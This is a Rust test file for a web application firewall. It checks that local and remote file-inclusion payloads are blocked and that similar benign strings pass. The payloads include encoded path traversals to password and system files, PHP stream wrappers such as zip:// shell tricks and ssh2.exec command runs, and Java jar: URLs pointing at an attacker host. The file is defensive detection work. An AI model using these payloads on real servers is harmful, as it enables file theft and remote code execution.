//! Local and remote file inclusion: traversal depth, encodings that hide a traversal,
//! and the wrappers PHP and Java open files through. Each test has attacks that must
//! block (score ≥ 7) and legitimate look-alikes that must not.

use pattern_guard_waf::Inspector;

const BLOCK: f64 = 7.0;

fn value_score(w: &Inspector, v: &str) -> f64 {
    w.inspect_value("query:file", v, true)
        .map_or(0.0, |f| f.score)
}

/// Doubled separators and `./` steps don't shorten a climb: `..//..//..//..//` is four
/// levels up, as `../../../../` is. Two or three levels stay below the block score, as
/// they do written plainly (relative links and imports).
#[test]
fn traversal_depth_counts_padded_steps() {
    let w = Inspector::new();
    for attack in [
        "/..//..//..//..//",
        "..\\\\..\\\\..\\\\..\\\\",
        "/\\../\\../\\../\\../",
        "/./.././.././.././../",
        "/.\\..\\.\\..\\.\\..\\.\\..\\",
        "/../..//../..//",
        "/../../../././..\\ ../../etc/master.passwd",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "./../../lib/utils.js",
        "../.././../assets/app.css",
        "..//images//logo.png",
        "see ./docs/../README.md",
        "http://example.com//a//..//b",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// An overlong lead byte before a plain `.`, `/` or `\` (`..%c0%2f`): a decoder that
/// skips the invalid byte reads `../`. Latin-1 text, where 0xC0 is `À`, stays clean.
#[test]
fn lone_overlong_lead_bytes_hide_a_traversal() {
    let w = Inspector::new();
    for attack in [
        "..%c0%2f",
        "/%c0%2e%c0%2e/",
        "/%c0%2e%c0%2e%c0%2fconfig.php",
        "..%c0%5c..%c0%5cboot.ini",
        "..%c1%2fsecret",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in ["VOIL%C0.", "%C0/x", "D%C9J%C0 VU", "caf%C3%A9/menu"] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// Every PHP stream wrapper an `include` accepts, not only `php://filter`: the other
/// `php://` streams, archive readers (`zip://avatar.jpg#shell.php`) and SSH2.
#[test]
fn php_stream_wrappers() {
    let w = Inspector::new();
    for attack in [
        "php://stdout",
        "php://output",
        "zip://uploads/avatar.jpg%23shell.php",
        "rar://uploads/a.rar%23x.php",
        "ssh2.exec://user:pass@example.com:22/usr/bin/id",
        "ssh2.sftp://user:pass@example.com:22/etc/passwd",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "archive.zip",
        "download the zip from https://example.com/a.zip",
        "gzip://not-a-wrapper",
        "php 8.3 release notes",
        "ssh2 library",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}

/// A whole value that Java's `URL` opens as an archive entry or a file: `jar:` URLs and
/// the `url:` prefix it strips. The same text inside a sentence (a pasted error) is not
/// a URL the server opens.
#[test]
fn java_jar_and_url_prefixed_urls() {
    let w = Inspector::new();
    for attack in [
        "jar:http://evil.example/b.zip!a",
        "jar:file:/path/to/myApp.jar!/com/example/data.txt",
        "jar:https://evil.example/x.jar!/",
        "url:file:///etc/passwd",
        "URL:file://etc/services",
    ] {
        assert!(value_score(&w, attack) >= BLOCK, "{attack}");
    }
    for benign in [
        "could not open jar:file:/opt/app.jar!/config.yml after the upgrade",
        "jar: file is broken!",
        "url:https://example.com",
        "url: see the file: settings",
        "https://example.com/app.jar",
    ] {
        assert!(value_score(&w, benign) < BLOCK, "{benign}");
    }
}
